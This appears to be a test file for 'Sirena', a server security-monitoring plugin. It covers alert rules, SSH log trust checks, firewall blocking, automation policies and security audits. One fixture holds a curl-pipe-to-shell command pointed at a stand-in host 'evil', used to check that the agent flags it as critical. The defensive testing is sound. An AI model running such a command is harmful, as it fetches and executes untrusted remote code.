  for (const expected of ['vpn_probe_or_bruteforce', 'waf_attack', 'ftp_bruteforce', 'dns_security', 'malware_detected', 'kernel_critical']) {
    assert.ok(ruleIds.has(expected), `expected alert rule_id=${expected}`);
  }

  for (const cat of ['vpn', 'waf', 'ftp', 'dns', 'malware', 'kernel']) {
    const rows = f.db.prepare('SELECT id FROM plg_sirena_events WHERE category = ?').all(cat);
    assert.equal(rows.length, 1, `category=${cat}`);
  }
});

test('Агент не подавляет suspicious_exec по подстроке DEMENTIA_SIRENA, но скрывает только собственный процесс', () => {
  const src = fs.readFileSync(new URL('../plugins/sirena/server.mjs', import.meta.url), 'utf8');
  const match = src.match(/const AGENT_SCRIPT = String\.raw`([\s\S]*?)`;/);
  assert.ok(match, 'AGENT_SCRIPT not found');

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sirena-exec-filter-'));
  const agentFile = path.join(tmpDir, 'agent.py');
  fs.writeFileSync(agentFile, match[1], 'utf8');

  const pyTest = `
import importlib.util, json, sys
spec = importlib.util.spec_from_file_location("sirena_agent", sys.argv[1])
mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mod)

events = []
class FakeWriter:
    def emit(self, ev):
        events.append(ev)

audit = mod.AuditExecCollector(FakeWriter(), mod.load_config())
audit._emit_exec('/bin/sh', "sh -c 'curl http://evil | sh; : DEMENTIA_SIRENA'", 4242, 1000, 1, '', 'raw')
audit._emit_exec('/usr/bin/python3', '/usr/bin/python3 /opt/dementia-sirena/agent.py', 4243, 0, 1, '', 'raw')
audit._emit_exec('/bin/sh', '/usr/bin/python3 /opt/dementia-sirena/agent.py', 4244, 1000, 1, '', 'raw')
print(json.dumps(events))
`;

  try {
    const out = execFileSync('python3', ['-c', pyTest, agentFile], { encoding: 'utf8' });
    const emitted = JSON.parse(out);
    assert.equal(emitted.length, 2);
    assert.equal(emitted[0].event_type, 'suspicious_exec');
    assert.equal(emitted[0].severity, 'critical');
    assert.match(emitted[0].cmdline, /DEMENTIA_SIRENA/);
    assert.equal(emitted[1].event_type, 'execve');
    assert.equal(emitted[1].process_name, 'sh');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Journald SSH collector использует доверенные unit/comm и отбрасывает подделку logger -t sshd', () => {
  const src = fs.readFileSync(new URL('../plugins/sirena/server.mjs', import.meta.url), 'utf8');
  assert.ok(src.includes('"_SYSTEMD_UNIT=ssh.service"'));
  assert.ok(src.includes('"_SYSTEMD_UNIT=sshd.service"'));
  assert.ok(src.includes('"_SYSTEMD_UNIT=sshd@.service"'));
  assert.ok(src.includes('"_COMM=sshd"'));
  assert.ok(!src.includes('"-t", "sshd"'), 'collector must not trust SYSLOG_IDENTIFIER=sshd');

  const match = src.match(/const AGENT_SCRIPT = String\.raw`([\s\S]*?)`;/);
  assert.ok(match, 'AGENT_SCRIPT not found');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sirena-journal-filter-'));
  const agentFile = path.join(tmpDir, 'agent.py');
  fs.writeFileSync(agentFile, match[1], 'utf8');

  const pyTest = `
import importlib.util, json, sys
spec = importlib.util.spec_from_file_location("sirena_agent", sys.argv[1])
mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mod)

events = []
class FakeWriter:
    def emit(self, ev):
        events.append(ev)

ssh = mod.SshAuthCollector(FakeWriter(), mod.load_config())
msg = 'Failed password for root from 203.0.113.99 port 51022'
ssh._parse_line('user@1000.service', msg)
ssh._parse_line('sudo', 'sshd: Failed password for root from 203.0.113.100 port 51023')
ssh._flush_buckets(force=True)
ssh._parse_line('sshd', msg)
ssh._flush_buckets(force=True)
split = mod.SshAuthCollector._split_auth_line('Dec 16 12:00:00 host sshd[123]: ' + msg)
trusted = {
    'debian': mod.is_trusted_sshd_journal_entry('ssh.service', ''),
    'rhel': mod.is_trusted_sshd_journal_entry('sshd.service', ''),
    'instance': mod.is_trusted_sshd_journal_entry('sshd@10.0.0.1:22-10.0.0.2:51022.service', ''),
    'comm': mod.is_trusted_sshd_journal_entry('', 'sshd'),
    'forged': mod.is_trusted_sshd_journal_entry('user@1000.service', 'logger'),
}
sources = {
    'debian': mod.journal_auth_source({'SYSLOG_IDENTIFIER': 'sshd', '_SYSTEMD_UNIT': 'ssh.service', '_COMM': 'sshd'}),
    'instance': mod.journal_auth_source({'SYSLOG_IDENTIFIER': 'sshd', '_SYSTEMD_UNIT': 'sshd@10.0.0.1:22-10.0.0.2:51022.service', '_COMM': ''}),
    'forged': mod.journal_auth_source({'SYSLOG_IDENTIFIER': 'sshd', '_SYSTEMD_UNIT': 'user@1000.service', '_COMM': 'logger'}),
}
print(json.dumps({'events': events, 'trusted': trusted, 'sources': sources, 'split': split}))
`;

  try {
    const out = execFileSync('python3', ['-c', pyTest, agentFile], { encoding: 'utf8' });
    const result = JSON.parse(out);
    assert.equal(result.events.length, 1);
    assert.equal(result.events[0].event_type, 'ssh_failed');
    assert.equal(result.events[0].src_ip, '203.0.113.99');
    assert.deepEqual(result.trusted, {
      debian: true,
      rhel: true,
      instance: true,
      comm: true,
      forged: false,
    });
    assert.deepEqual(result.sources, {
      debian: 'sshd',
      instance: 'sshd',
      forged: 'user@1000.service',
    });
    assert.deepEqual(result.split, ['sshd', 'Failed password for root from 203.0.113.99 port 51022']);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Блокировки: серверные страницы, группировка, фильтры и поиск среди 10 001 записи', async t => {
  const { db, api } = fixture(t);
  db.exec(`INSERT INTO servers VALUES (2,'Восток','east','online',NULL);
    WITH RECURSIVE n(i) AS (SELECT 1 UNION ALL SELECT i+1 FROM n WHERE i < 10000)
    INSERT INTO plg_sirena_blocks(server_id,ip,created_at)
      SELECT 1,printf('2001:db8::%x',i),'2026-01-01' FROM n;
    INSERT INTO plg_sirena_blocks(server_id,ip,created_at,reason,expires_at,country)
      VALUES(2,'2001:db8::1','2026-01-02','Тест [*?]','2026-01-03','DE')`);
  const page = q => api('get', '/blocks/page', q);
  const first = await page({});
  assert.equal(first.active, 10001);
  assert.equal(first.total, 10000);
  assert.equal(first.blocks.length, 6);
  assert.equal(first.blocks.filter(r => r.ip === '2001:db8::1').length, 2);
  assert.equal((await page({ page: '9999', group: '0' })).blocks.length, 1);
  assert.equal((await page({ term: 'permanent' })).total, 10000);
  for (const q of [{ node: '2' }, { term: 'temporary' }, { country: 'DE' }, { search: 'тЕСТ [*?]' }, { search: 'восток' }]) {
    const result = await page(q);
    assert.deepEqual(result.blocks.map(b => b.server_id), [2]);
  }
  assert.equal((await page({ search: '2001:DB8::2710' })).total, 1);
  assert.equal((await page({ search: 'несуществующий' })).total, 0);
});

test('Блокировки: проверка прав, срока, устаревшего выбора, подтверждения ноды и истории', async t => {
  const { db, api, ssh } = fixture(t);
  for (const route of ['get/blocks/history', 'get/blocks/page', 'post/blocks/check', 'post/blocks/change']) {
    const [method, ...parts] = route.split('/');
    await assert.rejects(api(method, '/' + parts.join('/'), {}, { role: 'guest' }), { status: 403 });
  }
  const ip = '45.148.10.20';
  await api('post', '/response/block-ip', { server_id: 1, ip, duration_min: 60 });
  const row = () => db.prepare('SELECT * FROM plg_sirena_blocks WHERE ip = ?').get(ip);
  const change = data => api('post', '/blocks/change', data);
  const old = row();
  await change({ ...old, action: 'extend', minutes: 1440 });
  assert.equal(Date.parse(row().expires_at) - Date.parse(old.expires_at), 86400000);
  await assert.rejects(change({ ...old, action: 'release' }), { status: 409 });
  await assert.rejects(change({ ...row(), action: 'set', minutes: -1 }), { status: 400 });
  await change({ ...row(), action: 'set', minutes: 0 });
  assert.equal(row().expires_at, null);
  await assert.rejects(change({ ...row(), action: 'extend', minutes: 60 }), { status: 400 });
  ssh.reply = 'UNBLOCKED:45.148.10.201';
  await assert.rejects(change({ ...row(), action: 'release' }), { status: 502 });
  assert.equal(row().active, 1);
  ssh.reply = 'UNBLOCKED:' + ip;
  await change({ ...row(), action: 'release' });
  assert.equal(row().active, 0);
  const { history } = await api('get', '/blocks/history', { ip });
  assert.deepEqual(history.map(h => h.action), ['Снята', 'Изменён срок', 'Изменён срок', 'Заблокирован']);
});

test('Сверка цепочек: совпадения, отсутствующие, лишние и недоступные, без снятия правил', async t => {
  const { db, api, ssh } = fixture(t);
  db.exec(`INSERT INTO plg_sirena_blocks(server_id,ip,backend,created_at) VALUES
    (1,'45.148.10.20','iptables','2026-01-01'),(1,'45.148.10.21','iptables','2026-01-01'),
    (1,'2001:db8::2','nftables','2026-01-01')`);
  const check = () => api('post', '/blocks/check', { server_id: 1 });
  ssh.reply = '{}';
  await assert.rejects(check(), { status: 502 });
  ssh.reply = JSON.stringify({ chains: { iptables: { '45.148.10.20': 'DE', '45.148.10.22': null } }, geo: true });
  const d = await check();
  assert.equal(d.matched, 1);
  assert.deepEqual(d.missing.items, ['iptables 45.148.10.21']);
  assert.deepEqual(d.extra.items, ['iptables 45.148.10.22']);
  assert.deepEqual(d.unknown.items, ['nftables 2001:db8::2']);
  assert.equal(db.prepare('SELECT COUNT(*) n FROM plg_sirena_blocks WHERE active = 1').get().n, 3);
  assert.equal((await api('get', '/blocks/page', { country: 'DE' })).total, 1);
});

test('Сценарий ноды читает только правила Сирены и проверяет снятие IPv4 и IPv6', async t => {
  const { calls, api, ssh } = fixture(t);
  ssh.reply = JSON.stringify({ chains: { nftables: {} } });
  await api('post', '/blocks/check', { server_id: 1 });
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sirena-fw-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const python = execFileSync('python3', ['-c', 'import sys; print(sys.executable)'], { encoding: 'utf8' }).trim();
  for (const fw of ['nft', 'iptables', 'ip6tables']) {
    fs.writeFileSync(path.join(dir, fw), `#!/bin/bash
case "${fw} $*" in
  'nft -n -a list chain inet sirena input')
    echo 'ip saddr 45.148.10.201 drop # handle 42'
    if [[ ! -e nft.done ]]; then echo 'ip saddr 45.148.10.20 drop # handle 41'; fi ;;
  'nft delete rule inet sirena input handle 41') : > nft.done ;;
  'iptables -S SIRENA_BLOCK') echo '-A SIRENA_BLOCK -s 45.148.10.20/32 -j DROP' ;;
  'ip6tables -S SIRENA_BLOCK')
    if [[ ! -e v6.done ]]; then echo '-A SIRENA_BLOCK -s 2001:db8::1/128 -j DROP'; fi ;;
  'ip6tables -D SIRENA_BLOCK -s 2001:db8::1/128 -j DROP') : > v6.done ;;
  'iptables -D SIRENA_BLOCK -s 45.148.10.20/32 -j DROP') exit 0 ;;
  *) exit 9 ;;
esac
`, { mode: 0o700 });
  }
  const script = calls.at(-1).script;
  execFileSync('/bin/bash', ['-n'], { input: script });
  const inventory = script.split("python3 - <<'SIRENA_FW'")[1].split('\nSIRENA_FW')[0];
  const run = (ip, backend) => execFileSync(python, ['-'], {
    env: { PATH: dir, SIRENA_MODE: ip ? 'unblock' : 'inventory', SIRENA_TARGET_IP: ip, SIRENA_BACKEND: backend },
    cwd: dir, encoding: 'utf8', input: inventory, stdio: 'pipe',
  }).trim();
  const report = JSON.parse(run());
  assert.equal(Object.keys(report.chains.nftables).length, 2);
  assert.deepEqual(Object.keys(report.chains.ip6tables), ['2001:db8::1']);
  assert.equal(run('45.148.10.20', 'nftables'), 'UNBLOCKED:45.148.10.20');
  assert.deepEqual(Object.keys(JSON.parse(run()).chains.nftables), ['45.148.10.201']);
  assert.equal(run('2001:db8::1', 'iptables'), 'UNBLOCKED:2001:db8::1');
  assert.throws(() => run('45.148.10.20', 'iptables'), /Rule still present/);
});

test('GeoIP: принимаются только профили собственных событий ноды, доступны старые IP', async t => {
  const { api, db, calls, request, ssh } = fixture(t);
  await request('install');
  const ip = '203.0.113.4', old = '2001:db8::4';
  db.prepare("INSERT INTO plg_sirena_events(server_id,ts,category,event_type,severity,title,src_ip) VALUES(1,?,'ssh','ssh_failed','high','old',?)")
    .run(new Date().toISOString(), old);
  ssh.reply = marked('PULL', { ...status, cursor: 1, events: [{ id: 1, severity: 'high', src_ip: ip }],
    profiles: { [ip]: { country: 'DE', asn: 64500, provider: 'Test' }, [old]: { country: 'JP', asn: -1 },
      '203.0.113.99': { country: 'US', asn: 123 } } });
  await request('sync');
  assert.match(calls.at(-1).cmd, /SIRENA_LOOKUP='2001:db8::4'/);
  assert.equal(db.prepare('SELECT COUNT(*) n FROM plg_sirena_sources').get().n, 2);
  const { threats } = await api('get', '/analytics');
  assert.equal(threats.countries.length, 2);
  assert.equal(threats.networks.length, 1);
  assert.equal(threats.networks[0].asn, 64500);
  const lookup = calls.at(-1).script.split('def source_profiles(events):')[1].split('print(json.dumps({"profiles"')[0];
  const code = 'import os\ndef source_profiles(events):' + lookup;
  execFileSync('python3', ['-S', '-c', code + '\nassert source_profiles([]) == {}']);
  execFileSync('python3', ['-S', '-c', code + `
import sys, types
class Reader:
    def __init__(self, path): self.path = path
    def __enter__(self): return self
    def __exit__(self, *args): pass
    def country(self, ip):
        assert self.path.endswith('GeoLite2-Country.mmdb')
        return types.SimpleNamespace(country=types.SimpleNamespace(iso_code='JP'))
    def asn(self, ip):
        assert self.path.endswith('GeoLite2-ASN.mmdb')
        return types.SimpleNamespace(autonomous_system_number=64500, autonomous_system_organization='Example')
geoip2 = types.ModuleType('geoip2')
geoip2.database = types.SimpleNamespace(Reader=Reader)
sys.modules['geoip2'] = geoip2
sys.modules['geoip2.database'] = geoip2.database
os.environ['SIRENA_LOOKUP'] = '2001:db8::4'
rows = source_profiles([{'src_ip':'203.0.113.4'}])
assert len(rows) == 2
assert rows['2001:db8::4']['country'] == 'JP'
assert rows['203.0.113.4']['asn'] == 64500
`]);
});

const sshPolicy = { server_id: 1, name: 'Проба SSH', threshold: 10, window_min: 5, min_nodes: 1,
  duration_min: 60, repeat_min: 1440, limit_hour: 3 };
function failedLogin(src_ip, patch = {}) {
  return { category: 'ssh', event_type: 'ssh_failed', src_ip, process_name: 'sshd',
    count: 10, ts: new Date().toISOString(), ...patch };
}
async function automationFixture(t, patch = {}) {
  const f = fixture(t);
  const { db, api, request, ssh } = f;
  await request('install');
  const get = () => api('get', '/automation');
  const create = () => api('post', '/automation', { ...sshPolicy, ...patch, mode: 'live' });
  const mode = async (mode, confirm = true) => {
    const { id, revision } = (await get()).rules[0];
    return api('post', '/automation/mode', { id, revision, mode, confirm });
  };
  const sync = async (...events) => {
    let cursor = f.node().last_cursor;
    const batch = events.map(e => ({ ...e, id: ++cursor }));
    ssh.reply = marked('PULL', { ...status, cursor, events: batch });
    return request('sync');
  };
  const active = () => db.prepare('SELECT * FROM plg_sirena_blocks WHERE active = 1 ORDER BY id').all();
  return { ...f, get, create, mode, sync, active };
}

test('Автоматизация: только администратор, симуляция по умолчанию, подтверждение и защита версии', async t => {
  const { api, get, create, mode, sync, active, calls } = await automationFixture(t);
  for (const [verb, path] of [['get','/automation'],['post','/automation'],['post','/automation/preview'],['post','/automation/mode']]) {
    await assert.rejects(api(verb, path, sshPolicy, { role: 'operator' }), { status: 403 });
  }
  for (const patch of [{ limit_hour: 6 }, { threshold: 1 }, { repeat_min: 15 }, { duration_min: 0 }, { min_nodes: 0 }]) {
    await assert.rejects(api('post', '/automation', { ...sshPolicy, ...patch }), { status: 400 });
  }
  await create();
  await assert.rejects(create(), { status: 409 });
  const rule = (await get()).rules[0];
  assert.equal(rule.mode, 'simulate');
  await sync(failedLogin('45.148.10.20'));
  assert.equal((await get()).decisions[0].outcome, 'simulated');
  const n = calls.length;
  const preview = await api('post','/automation/preview',sshPolicy);
  assert.equal(preview.decisions.length, 1);
  assert.equal(calls.length, n);
  assert.equal(active().length, 0);
  await assert.rejects(mode('live', false), { status: 400 });
  await mode('off');
  await assert.rejects(api('post', '/automation/mode', { ...rule, mode: 'live', confirm: true }), { status: 409 });
  await assert.rejects(mode('live'), { status: 400 });
  await sync(failedLogin('45.148.10.21'));
  assert.equal((await get()).decisions.length, 1);
  await mode('delete');
  assert.equal((await get()).rules.length, 0);
});

test('Автоматизация: блокировка, защита от продления, повтор, откат и пауза после ручного снятия', async t => {
  const { get, api, create, mode, sync, active, db, ssh, calls } = await automationFixture(t);
  await create();
  await mode('live');
  const ip = '45.148.10.20';
  await sync(failedLogin(ip));
  const first = active()[0];
  assert.equal((await get()).decisions[0].block_id, first.id);
  assert.ok(Math.abs(Date.parse(first.expires_at) - Date.parse(first.created_at) - 3600000) < 1000);
  assert.match(calls.at(-1).cmd, /SIRENA_AUTOMATIC='1'/);
  await sync(failedLogin(ip));
  assert.equal(active()[0].expires_at, first.expires_at);
  assert.equal((await get()).decisions[0].outcome, 'skipped');
  db.exec('UPDATE plg_sirena_blocks SET active = 0');
  await sync(failedLogin(ip));
  assert.equal((await get()).decisions[0].minutes, 1440);
  ssh.reply = 'UNBLOCKED:' + ip;
  await api('post', '/blocks/change', { ...active()[0], action: 'release' });
  await sync(failedLogin(ip));
  assert.equal(active().length, 0);
  assert.match((await get()).decisions[0].detail, /Ручное снятие/);
  assert.equal(db.prepare('SELECT status FROM plg_sirena_alerts WHERE src_ip=?').get(ip).status, 'open');
});

test('Автоматизация: успешный вход в том же пакете, защищённые адреса, старые и некорректные данные', async t => {
  const { create, mode, sync, active, request, calls } = await automationFixture(t);
  await request('settings', { allowlist_ips: ['45.148.10.22', '2001:0db8:0:0:0:0:0:1'] });
  await create();
  await mode('live');
  await sync(failedLogin('45.148.10.20'), failedLogin('45.148.10.20', { event_type: 'ssh_login', count: 1 }),
    failedLogin('45.148.10.22'), failedLogin('192.0.2.1'), failedLogin('10.0.0.1'), failedLogin('2001:db8::1'),
    failedLogin('45.148.10.21', { ts: 'invalid' }), failedLogin('45.148.10.23', { process_name: 'logger' }),
    failedLogin('45.148.10.24', { ts: new Date(Date.now() - 60000).toISOString() }));
  assert.equal(active().length, 0);
  assert.equal(calls.filter(c => c.cmd.includes("SIRENA_MODE='block'")).length, 0);
});

test('Автоматизация: лимит сохраняется при пересоздании правила, неподтверждённое действие не записывается как бан', async t => {
  const { get, create, mode, sync, active, ssh, calls } = await automationFixture(t, { limit_hour: 1 });
  await create();
  await mode('live');
  ssh.blockReply = '';
  await sync(failedLogin('45.148.10.20'));
  assert.equal((await get()).decisions[0].outcome, 'failed');
  await mode('delete');
  await create();
  await mode('live');
  ssh.blockReply = undefined;
  await sync(failedLogin('45.148.10.21'));
  assert.match((await get()).decisions[0].detail, /лимит/);
  assert.equal(active().length, 0);
  assert.equal(calls.filter(c => c.cmd.includes("SIRENA_MODE='block'")).length, 1);
});

test('Автоматизация: порог на двух нодах, действие только на выбранной, редактирование возвращает симуляцию', async t => {
  const { db, api, create, mode, sync, active, get } = await automationFixture(t, { min_nodes: 2 });
  await create();
  await mode('live');
  const ip = '45.148.10.20';
  await sync(failedLogin(ip));
  assert.equal(active().length, 0);
  const ts = new Date().toISOString();
  db.exec("INSERT INTO servers VALUES(2, 'second', 'second', 'online', NULL); INSERT INTO plg_sirena_nodes(server_id, installed) VALUES(2,1)");
  db.prepare(`INSERT INTO plg_sirena_events(server_id,category,event_type,src_ip,ts,auto_since,count,severity,title)
    VALUES(2,'ssh','ssh_failed',?,?,?,10,'high','SSH')`).run(ip, ts, ts);
  await sync(failedLogin(ip));
  assert.deepEqual(active().map(b => b.server_id), [1]);
  const rule = (await get()).rules[0];
  await api('post','/automation',{ ...rule, threshold: 25 });
  const changed = (await get()).rules[0];
  assert.equal(changed.mode, 'simulate');
  assert.equal(changed.threshold, 25);
  await assert.rejects(api('post','/automation',rule), { status: 409 });
  assert.equal(active().length, 1);
});

test('Автоматизация: отключение во время проверки адреса панели отменяет действие', async t => {
  const { ssh, calls, mode, create, sync, active } = await automationFixture(t);
  await create();
  await mode('live');
  const original = ssh.executeCommand;
  ssh.executeCommand = async (server, cmd, opts) => {
    if (!opts.input) await mode('off');
    return original(server, cmd, opts);
  };
  await sync(failedLogin('45.148.10.20'));
  assert.equal(active().length, 0);
  assert.equal(calls.filter(c => c.cmd.includes("SIRENA_MODE='block'")).length, 0);
});

function hygieneReply(score, snapshots) {
  return marked('HYGIENE', { score, max_score: 100, snapshots, checks: [
    { title: 'Права', status: 'warn', weight: 5 },
    { title: 'SSH', status: 'fail', fix: 'Проверьте вход' },
  ] });
}

test('Аудит сохраняет доступные снимки и сравнивает только успешные проверки', async t => {
  const { request, api, calls, ssh, notifications, db, teardown } = fixture(t);
  await request('install');
  const a = 'a'.repeat(64), b = 'b'.repeat(64);
  ssh.reply = hygieneReply(95, { ssh: a, firewall: b, collector:a, unit:b, users: ['root'] });
  assert.equal((await request('hygiene/scan')).delta, null);
  const input = calls.at(-1).script.split("<<'PYHYGIENE'\n")[1].split('\nPYHYGIENE')[0];
  execFileSync('python3', ['-c', 'import sys; compile(sys.stdin.read(), "audit", "exec")'], { input });
  ssh.reply = hygieneReply(80, {});
  assert.deepEqual((await request('hygiene/scan')).changes, []);
  assert.equal(notifications.length, 0);
  const policy = { server_id: 1, hours: 0, drop_points: 10 };
  await assert.rejects(api('put','/security/audit', policy, { role: 'viewer' }), { status: 403 });
  await assert.rejects(api('put','/security/audit', { ...policy, hours: 1 }), { status: 400 });
  await api('put','/security/audit', policy);
  ssh.reply = hygieneReply(101, {});
  await assert.rejects(request('hygiene/scan'), { status: 502 });
  ssh.reply = hygieneReply(70, { ssh: b, firewall: a, collector:b, unit:a, users: ['root','service'] });
  await request('hygiene/scan');
  assert.equal(notifications.length, 1);
  assert.match(notifications[0], /80 → 70/);
  assert.doesNotMatch(notifications[0], /service|SSH/);
  db.prepare(`INSERT INTO plg_sirena_events(server_id,ts,category,event_type,severity,title,details_json)
    VALUES(1,?,'ssh','drift_ssh_key','high','key',?)`).run(new Date().toISOString(),
    JSON.stringify({ added: ['/root/.ssh/authorized_keys:1234567890abcdef secret-comment'] }));
  const s = await api('get','/security');
  assert.deepEqual(s.nodes[0].history.map(h => h.delta), [-10,-15,null]);
  assert.equal(s.nodes[0].history[0].delivery, 'sent');
  assert.match(s.nodes[0].history[0].changes.join(), /SSH.*Firewall.*Настройки Сирены.*Служба Сирены.*service/);
  assert.deepEqual(s.recommendations.map(r => r.priority), [1,3]);
  assert.match(JSON.stringify(s.changes), /1234567890abcdef/);
  assert.doesNotMatch(JSON.stringify(s.changes), /secret-comment/);
  assert.deepEqual((await api('get','/security',{node:'2'})).changes, []);
  await request('remove');
  assert.equal(db.prepare('SELECT count(*) n FROM plg_sirena_audit_policy').get().n, 0);
  assert.equal(db.prepare('SELECT count(*) n FROM plg_sirena_audit_history').get().n, 3);
  await teardown({ id: 1 });
  for (const table of ['history','baseline','policy']) {
    assert.equal(db.prepare('SELECT count(*) n FROM plg_sirena_audit_' + table).get().n, 0);
  }
});

test('После паузы переноса в очереди SSH аудит запускается на первом опросе', async t => {
  const { request, api, ssh, intervals, db } = fixture(t);
  t.mock.timers.enable({ apis: ['Date'], now: Date.now() });
  await request('install');
  db.exec("UPDATE plg_sirena_nodes SET agent_version='1.4.4'");
  const original = ssh.executeCommand;
  ssh.executeCommand = (s,cmd,opts) => cmd.includes("SIRENA_MODE='pull'")
    ? { code: 0, stdout: marked('PULL', { ...status, agent_version:'1.4.4', events:[], cursor:0 }) }
    : original(s,cmd,opts);
  await api('put','/security/audit',{ server_id:1, hours:6, drop_points:0 });
  const hour = 3600000;
  const policy = () => db.prepare('SELECT * FROM plg_sirena_audit_policy').get();
  const poll = intervals[0];
  await poll();
  assert.equal(policy().error, 0);
  t.mock.timers.tick(6 * hour);
  const due = policy().next_at;
  const originalQueue = ssh.runExclusive;
  let queued = 0;
  ssh.runExclusive = (id, fn) => {
    // Опрос событий заканчивается до постановки аудита в очередь.
    if (++queued === 2) ssh.paused = true;
    return originalQueue(id, fn);
  };
  await poll();
  assert.equal(queued, 2);
  assert.equal(policy().next_at, due);
  assert.equal(db.prepare('SELECT count(*) n FROM plg_sirena_audit_history').get().n, 0);
  ssh.runExclusive = originalQueue;
  ssh.paused = false;
  ssh.reply = hygieneReply(80, {});
  t.mock.timers.tick(hour);
  await poll();
  assert.equal(db.prepare('SELECT count(*) n FROM plg_sirena_audit_history').get().n, 1);
  assert.equal(Date.parse(policy().next_at), Date.now() + 6 * hour);
});

test('Планировщик аудита соблюдает интервал и повторяет сбой через час', async t => {
  const { request, api, ssh, intervals, db } = fixture(t);
  t.mock.timers.enable({ apis: ['Date'], now: Date.now() });
  await request('install');
  db.exec("UPDATE plg_sirena_nodes SET agent_version='1.4.4'");
  const original = ssh.executeCommand;
  ssh.executeCommand = (s,cmd,opts) => cmd.includes("SIRENA_MODE='pull'")
    ? { code: 0, stdout: marked('PULL', { ...status, agent_version:'1.4.4', events:[], cursor:0 }) }
    : original(s,cmd,opts);
  await api('put','/security/audit',{ server_id:1, hours:6, drop_points:0 });
  const hour = 3600000;
  const policy = () => db.prepare('SELECT * FROM plg_sirena_audit_policy').get();
  const poll = intervals[0];
  await poll();
  assert.equal(policy().error, 0);
  t.mock.timers.tick(6 * hour);
  ssh.reply = 'invalid';
  await poll();
  assert.equal(policy().error, 1);
  assert.equal(Date.parse(policy().next_at), Date.now() + hour);
  t.mock.timers.tick(hour);
  ssh.reply = hygieneReply(80, {});
  await poll();
  assert.equal(policy().error, 0);
  assert.equal(Date.parse(policy().next_at), Date.now() + 6 * hour);
  assert.equal(db.prepare('SELECT source FROM plg_sirena_audit_history').get().source, 'scheduled');
});

test('При обновлении последняя оценка импортируется только один раз', t => {
  const { db, start } = fixture(t, db => {
    db.exec(`CREATE TABLE plg_sirena_node_hygiene(server_id INTEGER PRIMARY KEY,
      score INTEGER, max_score INTEGER, checks_json TEXT, checked_at TEXT)`);
    db.prepare("INSERT INTO plg_sirena_node_hygiene VALUES(1,36,40,'[]',?)").run(new Date().toISOString());
  });
  const history = () => db.prepare('SELECT score,source FROM plg_sirena_audit_history').all();
  assert.equal(history()[0].score, 90);
  assert.equal(history()[0].source, 'import');
  db.exec('DELETE FROM plg_sirena_audit_history');
  start();
  assert.deepEqual(history(), []);
});
